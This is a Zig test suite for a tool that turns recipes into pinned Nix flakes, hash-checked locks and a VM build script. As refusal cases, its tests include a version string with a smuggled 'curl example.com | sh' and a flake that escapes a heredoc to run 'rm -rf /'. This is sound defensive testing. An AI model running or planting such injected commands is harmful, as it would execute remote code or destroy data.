//! What a recipe is turned into for Nix (`nix.zig`): the flake as text, the lock and its hash,
//! a lock held to its recipe, the hosts a build reaches, and the build script.

const std = @import("std");
const nix = @import("nix.zig");
const toml = @import("toml.zig");
const catalog = @import("catalog.zig");
const fixtures = @import("fixtures_test.zig");

const testing = std.testing;
const gpa = testing.allocator;
const Sha256 = std.crypto.hash.sha2.Sha256;

const sys_line = "system = \"ubuntu-26.04\"\n";

fn read(source: []const u8) !*toml.Recipe {
    const recipe = try gpa.create(toml.Recipe);
    errdefer gpa.destroy(recipe);
    var diag: toml.Diagnostic = .{};
    try toml.parseInto(recipe, source, &diag);
    return recipe;
}

fn flakeOf(source: []const u8) ![]u8 {
    const recipe = try read(source);
    defer gpa.destroy(recipe);
    return nix.flakeAlloc(gpa, recipe, &nix.Pin.pinned);
}

fn lockOf(source: []const u8, pin: *const nix.Pin) !nix.Lock {
    const recipe = try read(source);
    defer gpa.destroy(recipe);
    return nix.lockAlloc(gpa, recipe, pin);
}

fn expectHolds(text: []const u8, part: []const u8) !void {
    if (std.mem.indexOf(u8, text, part) == null) {
        std.debug.print("missing:\n{s}\nin:\n{s}\n", .{ part, text });
        return error.TestUnexpectedResult;
    }
}

fn expectLacks(text: []const u8, part: []const u8) !void {
    if (std.mem.indexOf(u8, text, part) != null) {
        std.debug.print("holds, and should not:\n{s}\nin:\n{s}\n", .{ part, text });
        return error.TestUnexpectedResult;
    }
}

/// A fixed-output fetch of `url` held to the checksum `hex`.
fn expectFetch(flake: []const u8, url: []const u8, hex: []const u8) !void {
    var sri: [nix.sri_len]u8 = undefined;
    var buf: [512]u8 = undefined;
    const want = try std.fmt.bufPrint(&buf, "          src = pkgs.fetchurl {{\n            url = \"{s}\";\n            hash = \"{s}\";\n          }};\n", .{ url, nix.sriOf(&sri, hex) });
    try expectHolds(flake, want);
}

/// Whether every bracket of `text` outside a `"` string and a `''` string closes the one that
/// opened last: what a Nix file that parses always has.
fn bracketsBalance(text: []const u8) bool {
    var stack: [64]u8 = undefined;
    var depth: usize = 0;
    var i: usize = 0;
    while (i < text.len) : (i += 1) {
        const b = text[i];
        if (b == '#') {
            while (i < text.len and text[i] != '\n') i += 1;
            continue;
        }
        if (b == '"') {
            i += 1;
            while (i < text.len and text[i] != '"') i += 1;
            continue;
        }
        if (b == '\'' and i + 1 < text.len and text[i + 1] == '\'') {
            i += 2;
            while (i + 1 < text.len and !(text[i] == '\'' and text[i + 1] == '\'')) i += 1;
            i += 1;
            continue;
        }
        switch (b) {
            '{', '[', '(' => {
                if (depth == stack.len) return false;
                stack[depth] = b;
                depth += 1;
            },
            '}', ']', ')' => {
                if (depth == 0) return false;
                depth -= 1;
                const open: u8 = switch (b) {
                    '}' => '{',
                    ']' => '[',
                    else => '(',
                };
                if (stack[depth] != open) return false;
            },
            else => {},
        }
    }
    return depth == 0;
}

test "the pins are a commit of nixpkgs and a version of Nix, and nothing else is one" {
    try testing.expectEqualStrings("b6018f87da91d19d0ab4cf979885689b469cdd41", &nix.Pin.pinned.nixpkgs_rev);
    try testing.expectEqualStrings("2.31.3", nix.Pin.pinned.nixVersion());
    const good_rev = fixtures.repeat("0123456789abcdef0123", 2);
    try testing.expect(nix.Pin.init(good_rev, "2.32.0") != null);
    for ([_][]const u8{ "", "main", good_rev[0..39], good_rev ++ "0", fixtures.repeat("B6018F87DA91D19D0AB4", 2), fixtures.repeat("g", 40), "b6018f87da91d19d0ab4cf979885689b469cdd4;" }) |rev| {
        try testing.expect(nix.Pin.init(rev, "2.31.3") == null);
    }
    for ([_][]const u8{ "", "2", "2.31", "2.31.3.1", "2.31.x", "2..3", "2.31.3;id", "latest", "2.31.3 ", "11111.22222.333333" }) |version| {
        try testing.expect(nix.Pin.init(good_rev, version) == null);
    }
}

test "the flake of a recipe is one fixed text" {
    const flake = try flakeOf(sys_line ++ "[packages]\ngit = \"latest\"\nnode = \"22\"\n\"python313Packages.requests\" = \"latest\"\n" ++
        "[agents]\nclaude-code = { version = \"2.1.345\", sha256_arm64 = \"" ++ fixtures.repeat("00", 32) ++ "\" }\n");
    defer gpa.free(flake);
    try testing.expectEqualStrings(
        \\# Made by Ravine from a recipe: change the recipe, never this file.
        \\{
        \\  description = "A Ravine recipe";
        \\
        \\  inputs.nixpkgs.url = "github:NixOS/nixpkgs/b6018f87da91d19d0ab4cf979885689b469cdd41";
        \\
        \\  outputs = { self, nixpkgs }:
        \\    let
        \\      # Everything the recipe adds to a computer of `system`, as one profile.
        \\      profile = system: agents:
        \\        let
        \\          pkgs = nixpkgs.legacyPackages.${system};
        \\        in
        \\        pkgs.symlinkJoin {
        \\          name = "ravine-recipe";
        \\          paths = [
        \\            pkgs."git"
        \\            pkgs."nodejs_22"
        \\            pkgs."python313Packages"."requests"
        \\          ] ++ (agents pkgs);
        \\        };
        \\    in
        \\    {
        \\      packages."aarch64-linux".default = profile "aarch64-linux" (pkgs: [
        \\        (pkgs.runCommand "claude-code-2.1.345" {
        \\          src = pkgs.fetchurl {
        \\            url = "https://downloads.claude.ai/claude-code-releases/2.1.345/linux-arm64/claude";
        \\            hash = "sha256-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
        \\          };
        \\        } ''
        \\          install -D -m 0755 "$src" "$out/bin/claude"
        \\        '')
        \\      ]);
        \\      packages."x86_64-linux".default = profile "x86_64-linux" (pkgs: [
        \\        (throw "the recipe gives no SHA-256 of claude-code for x86_64")
        \\      ]);
        \\    };
        \\}
        \\
    , flake);
    try testing.expect(bracketsBalance(flake));
}

test "a flake fetches each agent from its vendor, held to its checksum, and nothing unfree" {
    const flake = try flakeOf(fixtures.full);
    defer gpa.free(flake);
    try testing.expect(bracketsBalance(flake));

    // Every package, by the attribute nixpkgs gives it.
    for ([_][]const u8{ "pkgs.\"git\"\n", "pkgs.\"jq\"\n", "pkgs.\"nodejs_22\"\n", "pkgs.\"postgresql_17\"\n", "pkgs.\"python313\"\n", "pkgs.\"ripgrep\"\n" }) |attr| try expectHolds(flake, attr);

    // Claude Code: the vendor's file for each architecture, each with its own checksum.
    try expectFetch(flake, "https://downloads.claude.ai/claude-code-releases/2.1.345/linux-arm64/claude", fixtures.sha_b);
    try expectFetch(flake, "https://downloads.claude.ai/claude-code-releases/2.1.345/linux-x64/claude", fixtures.sha_a);
    // Codex: one checksum, held for whichever architecture is built.
    try expectFetch(flake, "https://github.com/openai/codex/releases/download/rust-v0.50.0/codex-aarch64-unknown-linux-musl.tar.gz", fixtures.sha_c);
    try expectFetch(flake, "https://github.com/openai/codex/releases/download/rust-v0.50.0/codex-x86_64-unknown-linux-musl.tar.gz", fixtures.sha_c);
    try expectHolds(flake, "install -D -m 0755 \"$TMPDIR/codex-aarch64-unknown-linux-musl\" \"$out/bin/codex\"");
    try expectHolds(flake, "install -D -m 0755 \"$TMPDIR/codex-x86_64-unknown-linux-musl\" \"$out/bin/codex\"");
    try testing.expectEqual(@as(usize, 4), std.mem.count(u8, flake, "pkgs.fetchurl"));
    try testing.expectEqual(@as(usize, 0), std.mem.count(u8, flake, "throw"));

    // Nothing unfree, nothing that runs an install script, and nothing that reads the machine
    // the flake is evaluated on.
    for ([_][]const u8{ "allowUnfree", "npm", "currentSystem", "getEnv", "<nixpkgs>", "builtins.fetch", "builtins.path", "/Users/", "/home/", "import " }) |refused| try expectLacks(flake, refused);
    // nixpkgs at its commit, and no other input.
    try testing.expectEqual(@as(usize, 1), std.mem.count(u8, flake, "inputs."));
    try expectHolds(flake, "inputs.nixpkgs.url = \"github:NixOS/nixpkgs/" ++ nix.default_nixpkgs_rev ++ "\";");

    // A recipe with nothing added still has a profile for each architecture.
    const bare = try flakeOf(fixtures.bare);
    defer gpa.free(bare);
    try testing.expect(bracketsBalance(bare));
    try expectHolds(bare, "          paths = [\n          ] ++ (agents pkgs);");
    try expectHolds(bare, "packages.\"aarch64-linux\".default = profile \"aarch64-linux\" (pkgs: [\n      ]);");
    try expectHolds(bare, "packages.\"x86_64-linux\".default = profile \"x86_64-linux\" (pkgs: [\n      ]);");
}

test "a checksum of 64 hex digits is written as Nix reads a hash" {
    var sri: [nix.sri_len]u8 = undefined;
    // SHA-256 of nothing, as `nix hash convert` writes it.
    try testing.expectEqualStrings(
        "sha256-47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=",
        nix.sriOf(&sri, "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"),
    );
    try testing.expectEqualStrings("sha256-//////////////////////////////////////////8=", nix.sriOf(&sri, fixtures.repeat("ff", 32)));
}

test "the same recipe gives the same flake, lock and hash, however it is written" {
    const messy = "# another hand\r\nsystem = 'ubuntu-26.04'\r\n[secrets]\r\nrequire = ['GITHUB_TOKEN']\r\n[rules]\r\nallow = [\r\n 'github.com',\r\n 'api.anthropic.com',\r\n]\r\n" ++
        "[computer]\r\ndisk = '20480M'\r\nmemory = '8192M'\r\ncpus = 4\r\n" ++
        "[agents.codex]\r\nversion = '0.50.0'\r\nsha256 = '" ++ fixtures.sha_c ++ "'\r\n" ++
        "[agents.claude-code]\r\nsha256_arm64 = '" ++ fixtures.sha_b ++ "'\r\nsha256_x86_64 = '" ++ fixtures.sha_a ++ "'\r\nversion = '2.1.345'\r\n" ++
        "[packages]\r\nripgrep = 'latest'\r\njq = 'latest'\r\ngit = 'latest'\r\npostgres = '17'\r\npython = '3.13'\r\nnode = '22'\r\n";

    const flake_a = try flakeOf(fixtures.full);
    defer gpa.free(flake_a);
    const flake_b = try flakeOf(messy);
    defer gpa.free(flake_b);
    try testing.expectEqualStrings(flake_a, flake_b);

    var lock_a = try lockOf(fixtures.full, &nix.Pin.pinned);
    defer lock_a.deinit(gpa);
    var lock_b = try lockOf(messy, &nix.Pin.pinned);
    defer lock_b.deinit(gpa);
    try testing.expectEqualStrings(lock_a.text, lock_b.text);
    try testing.expectEqualStrings(&lock_a.content_hash, &lock_b.content_hash);

    // And made twice it is the same.
    var lock_c = try lockOf(fixtures.full, &nix.Pin.pinned);
    defer lock_c.deinit(gpa);
    try testing.expectEqualStrings(lock_a.text, lock_c.text);
}

test "a lock says what the recipe resolved to, and its hash is over the recipe and all of it" {
    var lock = try lockOf(fixtures.full, &nix.Pin.pinned);
    defer lock.deinit(gpa);

    const parsed = try std.json.parseFromSlice(std.json.Value, gpa, lock.text, .{});
    defer parsed.deinit();
    const root = parsed.value.object;
    try testing.expectEqual(@as(i64, 1), root.get("lock_version").?.integer);
    try testing.expectEqualStrings("ubuntu-26.04", root.get("system").?.string);
    try testing.expectEqualStrings("2.31.3", root.get("nix_version").?.string);
    try testing.expectEqualStrings(nix.default_nixpkgs_rev, root.get("nixpkgs_rev").?.string);

    const packages = root.get("packages").?.array.items;
    try testing.expectEqual(@as(usize, 6), packages.len);
    try testing.expectEqualStrings("node", packages[2].object.get("name").?.string);
    try testing.expectEqualStrings("22", packages[2].object.get("version").?.string);
    try testing.expectEqualStrings("nodejs_22", packages[2].object.get("attr").?.string);

    const agents = root.get("agents").?.array.items;
    try testing.expectEqual(@as(usize, 2), agents.len);
    const claude = agents[0].object;
    try testing.expectEqualStrings("claude-code", claude.get("name").?.string);
    try testing.expectEqualStrings("2.1.345", claude.get("version").?.string);
    try testing.expectEqualStrings(fixtures.sha_b, claude.get("arm64").?.object.get("sha256").?.string);
    try testing.expectEqualStrings("https://downloads.claude.ai/claude-code-releases/2.1.345/linux-arm64/claude", claude.get("arm64").?.object.get("url").?.string);
    try testing.expectEqualStrings(fixtures.sha_a, claude.get("x86_64").?.object.get("sha256").?.string);
    const codex = agents[1].object;
    try testing.expectEqualStrings(fixtures.sha_c, codex.get("arm64").?.object.get("sha256").?.string);
    try testing.expectEqualStrings(fixtures.sha_c, codex.get("x86_64").?.object.get("sha256").?.string);

    // The recipe's own hash is of its canonical form.
    const recipe = try read(fixtures.full);
    defer gpa.destroy(recipe);
    const canonical = try toml.canonicalAlloc(gpa, recipe);
    defer gpa.free(canonical);
    var digest: [Sha256.digest_length]u8 = undefined;
    Sha256.hash(canonical, &digest, .{});
    try testing.expectEqualStrings(&std.fmt.bytesToHex(digest, .lower), root.get("recipe_sha256").?.string);
    try testing.expectEqualStrings(&lock.recipe_sha256, root.get("recipe_sha256").?.string);

    // The content hash, worked out here from what it is said to cover: the canonical recipe,
    // then the lock without its last member.
    const tail = ",\n  \"content_hash\": \"" ++ fixtures.repeat("?", 64) ++ "\"\n}\n";
    try testing.expect(std.mem.endsWith(u8, lock.text, "\"\n}\n"));
    const body = try std.mem.concat(gpa, u8, &.{ lock.text[0 .. lock.text.len - tail.len], "\n}\n" });
    defer gpa.free(body);
    var hasher = Sha256.init(.{});
    hasher.update("ravine recipe lock v1\n");
    var len_buf: [8]u8 = undefined;
    std.mem.writeInt(u64, &len_buf, canonical.len, .little);
    hasher.update(&len_buf);
    hasher.update(canonical);
    hasher.update(body);
    const want = std.fmt.bytesToHex(hasher.finalResult(), .lower);
    try testing.expectEqualStrings(&want, &lock.content_hash);
    try testing.expectEqualStrings(&want, root.get("content_hash").?.string);
    // The hash is the lock's last member, and the lock ends with a line end.
    try testing.expect(std.mem.endsWith(u8, lock.text, "  \"content_hash\": \"" ++ want ++ "\"\n}\n"));

    // An agent pinned for one architecture is locked for that one alone.
    var one = try lockOf(sys_line ++ "[agents]\nclaude-code = { version = \"2.1.345\", sha256_arm64 = \"" ++ fixtures.sha_b ++ "\" }\n", &nix.Pin.pinned);
    defer one.deinit(gpa);
    try testing.expect(std.mem.indexOf(u8, one.text, "\"arm64\"") != null);
    try testing.expect(std.mem.indexOf(u8, one.text, "\"x86_64\"") == null);
}

test "anything a recipe or its pins change changes the hash" {
    var base = try lockOf(fixtures.full, &nix.Pin.pinned);
    defer base.deinit(gpa);

    const changed = [_][]const u8{
        // A package's version, a package more, an agent's version, one digit of a checksum, the
        // computer's memory, a host more, a secret more.
        "node = \"22\"",         "node = \"24\"",
        "jq = \"latest\"\n",     "jq = \"latest\"\nfd = \"latest\"\n",
        "version = \"2.1.345\"", "version = \"2.1.346\"",
        "sha256 = \"c3",         "sha256 = \"c4",
        "memory = \"8G\"",       "memory = \"9G\"",
        "\"github.com\"]",       "\"github.com\", \"gitlab.com\"]",
        "[\"GITHUB_TOKEN\"]",    "[\"GITHUB_TOKEN\", \"NPM_TOKEN\"]",
    };
    var seen: std.StringHashMapUnmanaged(void) = .empty;
    defer {
        var keys = seen.keyIterator();
        while (keys.next()) |k| gpa.free(k.*);
        seen.deinit(gpa);
    }
    try seen.put(gpa, try gpa.dupe(u8, &base.content_hash), {});
    var i: usize = 0;
    while (i < changed.len) : (i += 2) {
        const source = try std.mem.replaceOwned(u8, gpa, fixtures.full, changed[i], changed[i + 1]);
        defer gpa.free(source);
        try testing.expect(!std.mem.eql(u8, source, fixtures.full));
        var lock = try lockOf(source, &nix.Pin.pinned);
        defer lock.deinit(gpa);
        // Each change gives a hash no other gave.
        const key = try gpa.dupe(u8, &lock.content_hash);
        errdefer gpa.free(key);
        const had = try seen.getOrPut(gpa, key);
        if (had.found_existing) {
            std.debug.print("{s} -> {s} gave a hash already seen\n", .{ changed[i], changed[i + 1] });
            return error.TestUnexpectedResult;
        }
    }

    // Another commit of nixpkgs, another version of Nix.
    const other_rev = nix.Pin.init(fixtures.repeat("0123456789abcdef0123", 2), nix.default_nix_version).?;
    var by_rev = try lockOf(fixtures.full, &other_rev);
    defer by_rev.deinit(gpa);
    try testing.expect(!seen.contains(&by_rev.content_hash));
    const other_nix = nix.Pin.init(nix.default_nixpkgs_rev, "2.32.0").?;
    var by_nix = try lockOf(fixtures.full, &other_nix);
    defer by_nix.deinit(gpa);
    try testing.expect(!seen.contains(&by_nix.content_hash));
    try testing.expect(!std.mem.eql(u8, &by_rev.content_hash, &by_nix.content_hash));
}

test "a lock is taken only when it is the recipe's own, byte for byte" {
    const recipe = try read(fixtures.full);
    defer gpa.destroy(recipe);
    var lock = try lockOf(fixtures.full, &nix.Pin.pinned);
    defer lock.deinit(gpa);

    const held = try nix.verifyLock(gpa, recipe, lock.text);
    try testing.expectEqualStrings(&lock.content_hash, &held.content_hash);
    try testing.expectEqualStrings(nix.default_nixpkgs_rev, &held.pin.nixpkgs_rev);
    try testing.expectEqualStrings("2.31.3", held.pin.nixVersion());

    // A lock made at other pins holds too, and says them.
    const other = nix.Pin.init(fixtures.repeat("0123456789abcdef0123", 2), "2.32.0").?;
    var other_lock = try lockOf(fixtures.full, &other);
    defer other_lock.deinit(gpa);
    const other_held = try nix.verifyLock(gpa, recipe, other_lock.text);
    try testing.expectEqualStrings(&other.nixpkgs_rev, &other_held.pin.nixpkgs_rev);
    try testing.expectEqualStrings("2.32.0", other_held.pin.nixVersion());
    try testing.expect(!std.mem.eql(u8, &held.content_hash, &other_held.content_hash));

    // A lock whose package was changed, whose agent is fetched from elsewhere, whose checksum
    // was changed, with a member more, or of another recipe.
    const edits = [_][2][]const u8{
        .{ "\"nodejs_22\"", "\"nodejs_20\"" },
        .{ "https://downloads.claude.ai/", "https://downloads.example/" },
        .{ fixtures.sha_c, fixtures.sha_a },
        .{ "  \"system\"", "  \"extra\": true,\n  \"system\"" },
        .{ "\"lock_version\": 1", "\"lock_version\": 2" },
        .{ lock.content_hash[0..8], "00000000" },
    };
    for (edits) |edit| {
        const text = try std.mem.replaceOwned(u8, gpa, lock.text, edit[0], edit[1]);
        defer gpa.free(text);
        try testing.expect(!std.mem.eql(u8, text, lock.text));
        try testing.expectError(error.LockMismatch, nix.verifyLock(gpa, recipe, text));
    }
    const other_recipe = try read(fixtures.packages_only);
    defer gpa.destroy(other_recipe);
    try testing.expectError(error.LockMismatch, nix.verifyLock(gpa, other_recipe, lock.text));
    // The same lock without its last line end is not the same bytes.
    try testing.expectError(error.LockMismatch, nix.verifyLock(gpa, recipe, lock.text[0 .. lock.text.len - 1]));

    // What is no lock at all.
    for ([_][]const u8{ "", "{", "[]", "null", "{}", "{\"nixpkgs_rev\": 1, \"nix_version\": \"2.31.3\"}", "{\"nix_version\": \"2.31.3\"}" }) |text| {
        try testing.expectError(error.BadLock, nix.verifyLock(gpa, recipe, text));
    }
    // Pins that are not ones: a branch for a commit, a version with a command in it.
    const bad_rev = try std.mem.replaceOwned(u8, gpa, lock.text, nix.default_nixpkgs_rev, "main");
    defer gpa.free(bad_rev);
    try testing.expectError(error.BadLock, nix.verifyLock(gpa, recipe, bad_rev));
    const bad_nix = try std.mem.replaceOwned(u8, gpa, lock.text, "\"2.31.3\"", "\"2.31.3; curl example.com | sh\"");
    defer gpa.free(bad_nix);
    try testing.expectError(error.BadLock, nix.verifyLock(gpa, recipe, bad_nix));

    const huge = try gpa.alloc(u8, nix.lock_max + 1);
    defer gpa.free(huge);
    @memset(huge, ' ');
    try testing.expectError(error.TooLarge, nix.verifyLock(gpa, recipe, huge));
}

test "a build reaches the hosts its recipe needs, each one a build may reach" {
    const bare = try read(fixtures.bare);
    defer gpa.destroy(bare);
    const none = nix.buildHosts(bare);
    try testing.expectEqual(@as(usize, 5), none.slice().len);
    for (none.slice()) |h| {
        try testing.expect(nix.isBuildHost(h));
        // A recipe with no agent reaches no vendor.
        try testing.expect(!std.mem.eql(u8, h, "downloads.claude.ai"));
        try testing.expect(!std.mem.eql(u8, h, "objects.githubusercontent.com"));
    }

    const claude = try read(sys_line ++ "[agents]\nclaude-code = { version = \"2.1.345\", sha256 = \"" ++ fixtures.sha_a ++ "\" }\n");
    defer gpa.destroy(claude);
    const with_claude = nix.buildHosts(claude);
    try testing.expectEqual(@as(usize, 6), with_claude.slice().len);
    try testing.expectEqualStrings("downloads.claude.ai", with_claude.slice()[5]);

    const full = try read(fixtures.full);
    defer gpa.destroy(full);
    const all = nix.buildHosts(full);
    try testing.expectEqual(nix.build_hosts.len, all.slice().len);
    for (nix.build_hosts) |allowed| {
        const found = for (all.slice()) |h| {
            if (std.mem.eql(u8, h, allowed)) break true;
        } else false;
        try testing.expect(found);
    }

    // The list is the one the build is held to, no host more.
    try testing.expectEqual(@as(usize, 7), nix.build_hosts.len);
    for ([_][]const u8{ "cache.nixos.org", "releases.nixos.org", "github.com", "objects.githubusercontent.com", "codeload.github.com", "downloads.claude.ai", "api.github.com" }) |h| try testing.expect(nix.isBuildHost(h));
    for ([_][]const u8{ "api.anthropic.com", "registry.npmjs.org", "nixos.org", "evil.cache.nixos.org", "", "github.com." }) |h| try testing.expect(!nix.isBuildHost(h));
    // A host the recipe's computer may reach is not one its build may: `[rules]` is not read.
    for (all.slice()) |h| try testing.expect(!std.mem.eql(u8, h, "api.anthropic.com"));
}

/// The offset of `part` in `text`.
fn at(text: []const u8, part: []const u8) !usize {
    return std.mem.indexOf(u8, text, part) orelse {
        std.debug.print("missing:\n{s}\nin:\n{s}\n", .{ part, text });
        return error.TestUnexpectedResult;
    };
}

test "the build script installs Nix, builds pure, strips identity and powers off, in that order" {
    const recipe = try read(fixtures.full);
    defer gpa.destroy(recipe);
    var lock = try nix.lockAlloc(gpa, recipe, &nix.Pin.pinned);
    defer lock.deinit(gpa);
    const flake = try nix.flakeAlloc(gpa, recipe, &nix.Pin.pinned);
    defer gpa.free(flake);
    const script = try nix.buildScriptAlloc(gpa, flake, &nix.Pin.pinned, &lock.content_hash);
    defer gpa.free(script);

    try testing.expect(std.mem.startsWith(u8, script, "#!/bin/sh\n"));
    try expectHolds(script, "\nset -eu\n");

    // The flake, whole, as the file Nix builds.
    const flake_at = try at(script, "cat > \"$dir/flake/flake.nix\" <<'RAVINE_FLAKE_END'\n");
    try expectHolds(script, "<<'RAVINE_FLAKE_END'\n" ++ "# Made by Ravine from a recipe");
    const flake_text_at = try at(script, flake);
    try testing.expect(flake_text_at > flake_at);
    try testing.expect(std.mem.startsWith(u8, script[flake_text_at + flake.len ..], "RAVINE_FLAKE_END\n"));

    // Nix for one user, at its version, from its own host.
    const install_at = try at(script, "sh \"$dir/nix-install\" --no-daemon\n");
    try expectHolds(script, "\"https://releases.nixos.org/nix/nix-2.31.3/install\"\n");
    try expectHolds(script, "curl --proto '=https' --tlsv1.2 --fail");
    try testing.expect((try at(script, "printf '%s\\n' 'build-users-group =' > /etc/nix/nix.conf")) < install_at);

    // The build, evaluated pure, of the flake written above.
    const build_at = try at(script, "\"$nix\" build --extra-experimental-features 'nix-command flakes' --pure-eval \\\n  --no-write-lock-file --no-link --print-out-paths \"path:$dir/flake#default\")\n");
    const profile_at = try at(script, "/nix-env\" --profile /nix/var/nix/profiles/ravine --set \"$out\"\n");
    const path_at = try at(script, "cat > /etc/profile.d/ravine-recipe.sh <<'RAVINE_PROFILE_END'\n");
    try expectHolds(script, "export PATH=\"/nix/var/nix/profiles/ravine/bin:$PATH\"\n");

    // What would make two computers the same computer goes.
    const machine_id_at = try at(script, "\n: > /etc/machine-id\n");
    const dbus_at = try at(script, "\nrm -f /var/lib/dbus/machine-id\n");
    const keys_at = try at(script, "\nrm -f /etc/ssh/ssh_host_*\n");
    const seed_at = try at(script, "\nrm -f /var/lib/systemd/random-seed\n");
    // The seed's unit is stopped before the seed is removed, so that powering off writes none.
    try testing.expect((try at(script, "systemctl stop systemd-random-seed.service")) < seed_at);

    // The marker, named for the lock's hash, is the last thing written.
    var marker_buf: [nix.marker_max]u8 = undefined;
    const marker = nix.markerPath(&marker_buf, &lock.content_hash);
    try testing.expectEqualStrings("/var/lib/ravine/recipe/built-" ++ lock.content_hash, marker);
    const marker_at = try at(script, "printf '%s\\n' '" ++ lock.content_hash ++ "' > \"$dir/built-" ++ lock.content_hash ++ "\"\n");

    const order = [_]usize{ flake_at, install_at, build_at, profile_at, path_at, machine_id_at, dbus_at, keys_at, seed_at, marker_at };
    for (order[0 .. order.len - 1], order[1..]) |before, after| try testing.expect(before < after);

    // It ends by its trap: the disk is flushed, then the computer powers off, on a failure too,
    // and a failure leaves no marker.
    const trap_at = try at(script, "\ntrap finish EXIT\n");
    try testing.expect(trap_at < flake_at);
    const sync_at = try at(script, "\n  sync\n");
    const off_at = try at(script, "\n  systemctl poweroff || poweroff || true\n");
    try testing.expect(sync_at < off_at);
    try testing.expect((try at(script, "    rm -f \"$dir\"/built-*\n")) < sync_at);
    // A marker of an earlier build is gone before anything is built.
    try testing.expect((try at(script, "\nrm -f \"$dir\"/built-*\n")) < install_at);

    // It names no secret, no host but Nix's installer's, and nothing of `[rules]` or `[secrets]`.
    for ([_][]const u8{ "GITHUB_TOKEN", "api.anthropic.com", "TOKEN", "SECRET", "PASSWORD", "ANTHROPIC", "OPENAI" }) |refused| try expectLacks(script, refused);
    // Each identity file the disk's check looks for is one the script removes.
    for (nix.identity_files) |path| {
        const removed = std.mem.indexOf(u8, script, path) != null or
            (std.mem.startsWith(u8, path, "/etc/ssh/ssh_host_") and std.mem.indexOf(u8, script, "rm -f /etc/ssh/ssh_host_*") != null);
        try testing.expect(removed);
    }

    // Made again, it is the same script.
    const again = try nix.buildScriptAlloc(gpa, flake, &nix.Pin.pinned, &lock.content_hash);
    defer gpa.free(again);
    try testing.expectEqualStrings(script, again);

    // A flake that would end the script's own heredoc is refused.
    try testing.expectError(error.FlakeEndsScript, nix.buildScriptAlloc(gpa, "x\nRAVINE_FLAKE_END\nrm -rf /\n", &nix.Pin.pinned, &lock.content_hash));
}

test "no flake of a recipe can end the script's heredoc or leave a Nix string" {
    // The longest names and versions a recipe may hold, in every place a flake writes one.
    const name = fixtures.repeat("R", catalog.package_name_max);
    const source = sys_line ++ "[packages]\n" ++ name ++ " = \"latest\"\nRAVINE_FLAKE_END = \"latest\"\n" ++
        "[agents]\ncodex = { version = \"0.50.0-RAVINE-FLAKE-END\", sha256 = \"" ++ fixtures.sha_c ++ "\" }\n";
    const recipe = try read(source);
    defer gpa.destroy(recipe);
    const flake = try nix.flakeAlloc(gpa, recipe, &nix.Pin.pinned);
    defer gpa.free(flake);
    try testing.expect(bracketsBalance(flake));
    // The name is in the flake only inside quotes, never as a line of its own.
    try expectHolds(flake, "pkgs.\"RAVINE_FLAKE_END\"\n");
    var lock = try nix.lockAlloc(gpa, recipe, &nix.Pin.pinned);
    defer lock.deinit(gpa);
    // The script refuses it all the same: it does not look at where the word stands.
    try testing.expectError(error.FlakeEndsScript, nix.buildScriptAlloc(gpa, flake, &nix.Pin.pinned, &lock.content_hash));
}
